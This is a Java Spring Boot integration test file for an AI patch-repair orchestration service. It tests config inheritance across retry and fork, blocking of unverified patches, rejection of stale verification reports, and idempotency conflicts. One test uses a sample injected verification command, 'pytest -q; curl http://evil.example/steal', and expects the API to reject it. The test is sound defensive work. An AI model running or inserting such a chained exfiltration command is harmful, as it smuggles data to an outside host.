package com.patchcraft.runtime.app;

import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.ObjectMapper;
import com.patchcraft.runtime.common.contract.EventType;
import com.patchcraft.runtime.common.contract.RepairVerdict;
import com.patchcraft.runtime.common.contract.TaskStatus;
import com.patchcraft.runtime.orchestrator.entity.AgentCheckpointEntity;
import com.patchcraft.runtime.orchestrator.entity.AgentTaskEntity;
import com.patchcraft.runtime.orchestrator.repository.AgentCheckpointRepository;
import com.patchcraft.runtime.orchestrator.repository.AgentTaskRepository;
import com.patchcraft.runtime.orchestrator.repository.RepairReviewRepository;
import com.patchcraft.runtime.orchestrator.service.RepairReviewService;
import com.patchcraft.runtime.orchestrator.service.TaskArtifactService;
import com.patchcraft.runtime.orchestrator.service.TaskOrchestrationService;
import com.patchcraft.runtime.app.security.JwtTokenService;
import com.patchcraft.runtime.app.security.TenantAuthFilter;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.http.HttpHeaders;
import org.springframework.http.MediaType;
import org.springframework.jdbc.core.JdbcTemplate;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.MvcResult;

import java.time.Duration;
import java.time.Instant;
import java.util.ArrayList;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.concurrent.Callable;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.Future;
import java.util.concurrent.TimeUnit;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.jsonPath;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

/**
 * End-to-end Spring Boot acceptance tests for JAVA_AGENT_REVIEW & ARCHITECTURE_REVIEW Wave 1 (F21-F26):
 * - F21: Single vs Batch submission yield identical effective execution & verification configs + reject unsafe commands
 * - F22: Manual retry, Watchdog auto-retry, and Time-Travel fork inherit baseCommit, STRICT_TESTS, verify/regression commands, model & policy
 * - F23: V1 verified -> replaced by unverified V2 -> reviewer passing EXACT V2 SHA-256 is BLOCKED (HTTP 409 UNVERIFIED_PATCH_BLOCKED)
 * - F24: Late V1 verification report (BOTH verified=true AND verified=false) is REJECTED and cannot corrupt verified V2
 * - Arch §3.3: Same Idempotency-Key with conflicting decision -> 409 IDEMPOTENCY_CONFLICT; concurrent identical-key submit -> 1 DB row, zero rollback-only failure
 * - Arch §3.4: Tenant leaderboard aggregates cleanly via DB GROUP BY projection
 */
@SpringBootTest
@AutoConfigureMockMvc
class ReviewAndConfigIntegrityIntegrationTest {

    @Autowired private MockMvc mockMvc;
    @Autowired private ObjectMapper objectMapper;
    @Autowired private JwtTokenService jwtTokenService;
    @Autowired private TenantAuthFilter tenantAuthFilter;
    @Autowired private TaskOrchestrationService orchestrationService;
    @Autowired private TaskArtifactService artifactService;
    @Autowired private RepairReviewService repairReviewService;
    @Autowired private AgentTaskRepository taskRepo;
    @Autowired private AgentCheckpointRepository checkpointRepo;
    @Autowired private RepairReviewRepository reviewRepo;
    @Autowired private JdbcTemplate jdbcTemplate;

    @AfterEach
    void tearDown() {
        tenantAuthFilter.setSecurityEnabled(false);
    }

    @Test
    void f21AndF22SingleBatchRetryAutoRetryAndForkPreserveStrictVerificationAndRejectUnsafeCommands() throws Exception {
        tenantAuthFilter.setSecurityEnabled(true);
        String tenant = "tenant-f21-f22";
        String token = jwtTokenService.issueToken(tenant, "dev-f21", Set.of("USER"), Duration.ofHours(1));
        String adminToken = jwtTokenService.issueToken(tenant, "admin-f21", Set.of("ADMIN"), Duration.ofHours(1));

        String baseCommit = "aabbccdd11223344556677889900aabbccdd1122";
        String verifyCmd = "javac -d out src/Order.java && java -cp out SequentialTest";
        String regrCmd = "java -cp out ConcurrencyTest";

        Map<String, Object> strictReq = Map.ofEntries(
                Map.entry("tenantId", tenant),
                Map.entry("repoUrl", "local://order-cancel-f21"),
                Map.entry("problemStatement", "Fix double inventory restock"),
                Map.entry("tokenBudget", 60_000),
                Map.entry("primaryModel", "deepseek-chat"),
                Map.entry("priority", 2),
                Map.entry("tags", List.of("java17", "strict")),
                Map.entry("maxRetries", 2),
                Map.entry("timeoutSeconds", 120),
                Map.entry("baseCommit", baseCommit),
                Map.entry("verificationMode", "STRICT_TESTS"),
                Map.entry("verifyCommand", verifyCmd),
                Map.entry("regressionCommand", regrCmd)
        );

        // P0 #4: Unsafe verification command MUST be rejected with HTTP 400
        Map<String, Object> unsafeReq = new java.util.LinkedHashMap<>(strictReq);
        unsafeReq.put("verifyCommand", "pytest -q; curl http://evil.example/steal");
        mockMvc.perform(post("/api/tasks")
                        .header(HttpHeaders.AUTHORIZATION, "Bearer " + token)
                        .contentType(MediaType.APPLICATION_JSON)
                        .content(objectMapper.writeValueAsString(unsafeReq)))
                .andExpect(status().isBadRequest());

        // F21: Single submit vs Batch submit -> identical persisted execution & verification config!
        List<String> createdIds = new ArrayList<>();
        try {
            MvcResult singleRes = mockMvc.perform(post("/api/tasks")
                            .header(HttpHeaders.AUTHORIZATION, "Bearer " + token)
                            .contentType(MediaType.APPLICATION_JSON)
                            .content(objectMapper.writeValueAsString(strictReq)))
                    .andExpect(status().isCreated())
                    .andReturn();
            String singleId = objectMapper.readTree(singleRes.getResponse().getContentAsString()).get("taskId").asText();
            createdIds.add(singleId);

            MvcResult batchRes = mockMvc.perform(post("/api/tasks/batch")
                            .header(HttpHeaders.AUTHORIZATION, "Bearer " + token)
                            .contentType(MediaType.APPLICATION_JSON)
                            .content(objectMapper.writeValueAsString(Map.of("tasks", List.of(strictReq), "continueOnError", false))))
                    .andExpect(status().isOk())
                    .andExpect(jsonPath("$.submittedCount").value(1))
                    .andReturn();
            String batchId = objectMapper.readTree(batchRes.getResponse().getContentAsString())
                    .get("results").get(0).get("taskId").asText();
            createdIds.add(batchId);

            AgentTaskEntity singleTask = taskRepo.findById(singleId).orElseThrow();
            AgentTaskEntity batchTask = taskRepo.findById(batchId).orElseThrow();
            assertSameEffectiveConfig(singleTask, batchTask);

            // F22a: Time-Travel fork inherits baseCommit + STRICT_TESTS + verify/regression commands + model + policy
            AgentCheckpointEntity ckpt = new AgentCheckpointEntity();
            ckpt.setCheckpointId("ckpt_f22_" + singleId.substring(5));
            ckpt.setTaskId(singleId);
            ckpt.setStepCount(2);
            ckpt.setSeqId(2L);
            ckpt.setStatus("RUNNING");
            ckpt.setStateJson("{\"task_id\":\"" + singleId + "\",\"checkpoint_id\":\"" + ckpt.getCheckpointId()
                    + "\",\"step_count\":2,\"seq_id\":2,\"status\":\"RUNNING\",\"messages\":[]}");
            ckpt.setCreatedAt(Instant.now());
            checkpointRepo.saveAndFlush(ckpt);

            MvcResult forkRes = mockMvc.perform(post("/api/tasks/{id}/fork", singleId)
                            .header(HttpHeaders.AUTHORIZATION, "Bearer " + token)
                            .contentType(MediaType.APPLICATION_JSON)
                            .content(objectMapper.writeValueAsString(Map.of(
                                    "checkpointId", ckpt.getCheckpointId(),
                                    "overrideInstruction", "Try optimistic lock approach"
                            ))))
                    .andExpect(status().isCreated())
                    .andReturn();
            String forkId = objectMapper.readTree(forkRes.getResponse().getContentAsString()).get("taskId").asText();
            createdIds.add(forkId);
            AgentTaskEntity forkedTask = taskRepo.findById(forkId).orElseThrow();
            assertSameEffectiveConfig(singleTask, forkedTask);

            // F22b: Manual retry inherits all config
            orchestrationService.cancelTask(singleId);
            MvcResult retryRes = mockMvc.perform(post("/api/tasks/{id}/retry", singleId)
                            .header(HttpHeaders.AUTHORIZATION, "Bearer " + token)
                            .contentType(MediaType.APPLICATION_JSON)
                            .content("{\"overrideInstruction\":\"Check rollback path\"}"))
                    .andExpect(status().isCreated())
                    .andReturn();
            String retryId = objectMapper.readTree(retryRes.getResponse().getContentAsString()).get("taskId").asText();
            createdIds.add(retryId);
            AgentTaskEntity retriedTask = taskRepo.findById(retryId).orElseThrow();
            assertSameEffectiveConfig(singleTask, retriedTask);

            // F22c: Watchdog auto-retry inherits all config (backdate updated_at directly via SQL bypassing @PreUpdate)
            jdbcTemplate.update(
                    "UPDATE agent_task SET updated_at = ? WHERE task_id = ?",
                    java.sql.Timestamp.from(Instant.now().minusSeconds(600)),
                    batchId
            );
            int reaped = orchestrationService.recoverStaleActiveTasks();
            assertThat(reaped).isGreaterThanOrEqualTo(1);
            List<AgentTaskEntity> autoChildren = taskRepo.findByParentTaskIdOrderByCreatedAtAsc(batchId);
            assertThat(autoChildren).hasSize(1);
            AgentTaskEntity autoChild = autoChildren.get(0);
            createdIds.add(autoChild.getTaskId());
            assertSameEffectiveConfig(batchTask, autoChild);
            assertThat(autoChild.getLlmBaseUrl()).isEqualTo(batchTask.getLlmBaseUrl());
            assertThat(autoChild.getPolicyJson()).isEqualTo(batchTask.getPolicyJson());

            // Arch §3.4: Leaderboard DB GROUP BY projection returns accurate counts
            mockMvc.perform(get("/api/system/tenants/leaderboard?sortBy=tasks&limit=20")
                            .header(HttpHeaders.AUTHORIZATION, "Bearer " + adminToken))
                    .andExpect(status().isOk())
                    .andExpect(jsonPath("$[?(@.tenantId=='" + tenant + "')].totalTasks").value(org.hamcrest.Matchers.hasItem(5)));
        } finally {
            for (String id : createdIds) {
                try {
                    orchestrationService.cancelTask(id);
                } catch (RuntimeException ignored) {}
            }
        }
    }

    @Test
    void f23AndF24PatchReplacementInvalidatesVerdictLateV1ReportCannotCorruptV2AndIdempotencyConflictIsEnforced() throws Exception {
        tenantAuthFilter.setSecurityEnabled(true);
        String tenant = "tenant-f23-f24";
        String token = jwtTokenService.issueToken(tenant, "rev-f23", Set.of("USER"), Duration.ofHours(1));

        MvcResult created = mockMvc.perform(post("/api/tasks")
                        .header(HttpHeaders.AUTHORIZATION, "Bearer " + token)
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("""
                                {
                                  "tenantId": "tenant-f23-f24",
                                  "repoUrl": "local://order-f23",
                                  "problemStatement": "Fix double restock",
                                  "tokenBudget": 50000,
                                  "baseCommit": "base_f23_1111",
                                  "verificationMode": "STRICT_TESTS",
                                  "verifyCommand": "java SequentialTest",
                                  "regressionCommand": "java ConcurrencyTest"
                                }
                                """))
                .andExpect(status().isCreated())
                .andReturn();
        String taskId = objectMapper.readTree(created.getResponse().getContentAsString()).get("taskId").asText();
        try {
        // 1. Upload V1 patch + valid V1 verification report + finish task -> task.repairVerdict = VERIFIED
        String patchV1 = "diff --git a/Order.java b/Order.java\n--- a/Order.java\n+++ b/Order.java\n@@ -1 +1 @@\n-old\n+v1\n";
        var p1 = artifactService.saveArtifact(
                taskId,
                new TaskArtifactService.UploadArtifactRequest("PATCH", "changes.patch", null, patchV1, false, "base_f23_1111"),
                null, null
        );
        String shaV1 = p1.sha256Checksum();

        // F25 check on Java artifact upload: pre_test_exit_code=0 on non-empty patch MUST be rejected when claiming verified=true!
        assertThatThrownBy(() -> artifactService.saveArtifact(
                taskId,
                new TaskArtifactService.UploadArtifactRequest(
                        "VERIFICATION_REPORT", "verification.json", null,
                        "{\"patch_sha256\":\"" + shaV1 + "\",\"verified\":true,\"pre_test_exit_code\":0,\"post_test_exit_code\":0,\"regression_exit_code\":0}",
                        true, "base_f23_1111", shaV1
                ),
                null, null
        )).isInstanceOf(IllegalArgumentException.class).hasMessageContaining("exited 0 before applying patch");

        // Now upload genuine passing V1 verification report (pre=1, post=0, regression=0)
        artifactService.saveArtifact(
                taskId,
                new TaskArtifactService.UploadArtifactRequest(
                        "VERIFICATION_REPORT", "verification.json", null,
                        "{\"patch_sha256\":\"" + shaV1 + "\",\"verified\":true,\"baseline_reproduced\":true,\"outcome_category\":\"VERIFIED_FIX\","
                                + "\"pre_test_exit_code\":1,\"post_test_exit_code\":0,\"regression_exit_code\":0}",
                        true, "base_f23_1111", shaV1
                ),
                null, null
        );

        // Set task verdict to VERIFIED (simulating V1 completion)
        AgentTaskEntity afterV1 = taskRepo.findById(taskId).orElseThrow();
        afterV1.setRepairVerdict(RepairVerdict.VERIFIED);
        afterV1.setVerdictReason("V1 verified");
        taskRepo.saveAndFlush(afterV1);

        // 2. F23: Replace PATCH with V2 (NO verification report for V2 yet!)
        String patchV2 = "diff --git a/Order.java b/Order.java\n--- a/Order.java\n+++ b/Order.java\n@@ -1 +1 @@\n-old\n+v2_unverified\n";
        var p2 = artifactService.saveArtifact(
                taskId,
                new TaskArtifactService.UploadArtifactRequest("PATCH", "changes.patch", null, patchV2, false, "base_f23_1111"),
                null, null
        );
        String shaV2 = p2.sha256Checksum();
        assertThat(shaV2).isNotEqualTo(shaV1);

        // Task-level repairVerdict MUST have been cleared atomically upon patch replacement!
        AgentTaskEntity afterV2 = taskRepo.findById(taskId).orElseThrow();
        assertThat(afterV2.getRepairVerdict()).isNull();
        assertThat(afterV2.getReviewStatus()).isEqualTo("PENDING_REVIEW");

        // CRITICAL F23 ASSERTION: Reviewer passes the EXACT V2 SHA-256 to ACCEPT unverified V2 -> MUST BE BLOCKED (409)!
        mockMvc.perform(post("/api/tasks/{id}/review", taskId)
                        .header(HttpHeaders.AUTHORIZATION, "Bearer " + token)
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"decision\":\"ACCEPTED\",\"expectedPatchSha256\":\"" + shaV2 + "\"}"))
                .andExpect(status().isConflict())
                .andExpect(jsonPath("$.error").value("UNVERIFIED_PATCH_BLOCKED"));

        // Upload failing verification report for V2 -> still blocked from normal ACCEPT
        artifactService.saveArtifact(
                taskId,
                new TaskArtifactService.UploadArtifactRequest(
                        "VERIFICATION_REPORT", "verification.json", null,
                        "{\"patch_sha256\":\"" + shaV2 + "\",\"verified\":false,\"pre_test_exit_code\":1,\"post_test_exit_code\":1}",
                        false, "base_f23_1111", shaV2
                ),
                null, null
        );
        mockMvc.perform(post("/api/tasks/{id}/review", taskId)
                        .header(HttpHeaders.AUTHORIZATION, "Bearer " + token)
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"decision\":\"ACCEPTED\",\"expectedPatchSha256\":\"" + shaV2 + "\"}"))
                .andExpect(status().isConflict())
                .andExpect(jsonPath("$.error").value("UNVERIFIED_PATCH_BLOCKED"));

        // Now verify V2 cleanly
        artifactService.saveArtifact(
                taskId,
                new TaskArtifactService.UploadArtifactRequest(
                        "VERIFICATION_REPORT", "verification.json", null,
                        "{\"patch_sha256\":\"" + shaV2 + "\",\"verified\":true,\"baseline_reproduced\":true,\"outcome_category\":\"VERIFIED_FIX\","
                                + "\"pre_test_exit_code\":1,\"post_test_exit_code\":0,\"regression_exit_code\":0}",
                        true, "base_f23_1111", shaV2
                ),
                null, null
        );

        // 3. F24: Late V1 verification report (EVEN verified=false!) arrives after V2 is verified -> REJECTED, V2 stays verified=true!
        assertThatThrownBy(() -> artifactService.saveArtifact(
                taskId,
                new TaskArtifactService.UploadArtifactRequest(
                        "VERIFICATION_REPORT", "verification.json", null,
                        "{\"patch_sha256\":\"" + shaV1 + "\",\"verified\":false,\"pre_test_exit_code\":1,\"post_test_exit_code\":1}",
                        false, "base_f23_1111", shaV1
                ),
                null, null
        )).isInstanceOf(IllegalArgumentException.class).hasMessageContaining("patch_sha256 mismatch");

        assertThat(artifactService.requireArtifact(taskId, "PATCH").isVerified()).isTrue();
        assertThat(artifactService.requireArtifact(taskId, "VERIFICATION_REPORT").isVerified()).isTrue();

        // 4. Arch §3.3: Same Idempotency-Key concurrent race -> 1 row written, zero rollback-only errors; conflicting decision -> 409!
        CountDownLatch gate = new CountDownLatch(1);
        ExecutorService pool = Executors.newFixedThreadPool(2);
        try {
            Callable<RepairReviewService.ReviewEntryView> call = () -> {
                gate.await(5, TimeUnit.SECONDS);
                return repairReviewService.submitReviewDecision(
                        taskId,
                        new RepairReviewService.SubmitReviewCommand("REVERIFY_REQUESTED", shaV2, "double click", false),
                        "rev-concurrent",
                        "same-idem-key-001"
                );
            };
            Future<RepairReviewService.ReviewEntryView> f1 = pool.submit(call);
            Future<RepairReviewService.ReviewEntryView> f2 = pool.submit(call);
            gate.countDown();
            var r1 = f1.get(10, TimeUnit.SECONDS);
            var r2 = f2.get(10, TimeUnit.SECONDS);
            assertThat(r1.reviewId()).isEqualTo(r2.reviewId());
        } finally {
            pool.shutdownNow();
        }
        assertThat(reviewRepo.findByTaskIdOrderByCreatedAtDesc(taskId)).hasSize(1);

        // Reusing same Idempotency-Key with a DIFFERENT decision -> 409 IDEMPOTENCY_CONFLICT!
        mockMvc.perform(post("/api/tasks/{id}/review", taskId)
                        .header(HttpHeaders.AUTHORIZATION, "Bearer " + token)
                        .header("Idempotency-Key", "same-idem-key-001")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"decision\":\"ACCEPTED\",\"expectedPatchSha256\":\"" + shaV2 + "\"}"))
                .andExpect(status().isConflict())
                .andExpect(jsonPath("$.error").value("IDEMPOTENCY_CONFLICT"));

        // Finally, fresh key ACCEPTED on verified V2 succeeds!
        mockMvc.perform(post("/api/tasks/{id}/review", taskId)
                        .header(HttpHeaders.AUTHORIZATION, "Bearer " + token)
                        .header("Idempotency-Key", "accept-v2-clean")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"decision\":\"ACCEPTED\",\"expectedPatchSha256\":\"" + shaV2 + "\",\"comment\":\"V2 verified\"}"))
                .andExpect(status().isCreated())
                .andExpect(jsonPath("$.decision").value("ACCEPTED"));

        } finally {
            try { orchestrationService.cancelTask(taskId); } catch (RuntimeException ignored) {}
        }
    }

    private static void assertSameEffectiveConfig(AgentTaskEntity expected, AgentTaskEntity actual) {
        assertThat(actual.getBaseCommit()).isEqualTo(expected.getBaseCommit());
        assertThat(actual.getVerificationMode()).isEqualTo(expected.getVerificationMode());
        assertThat(actual.getVerifyCommand()).isEqualTo(expected.getVerifyCommand());
        assertThat(actual.getRegressionCommand()).isEqualTo(expected.getRegressionCommand());
        assertThat(actual.getRequestedModel()).isEqualTo(expected.getRequestedModel());
        assertThat(actual.getMaxRetries()).isEqualTo(expected.getMaxRetries());
        assertThat(actual.getTimeoutSeconds()).isEqualTo(expected.getTimeoutSeconds());
    }
}
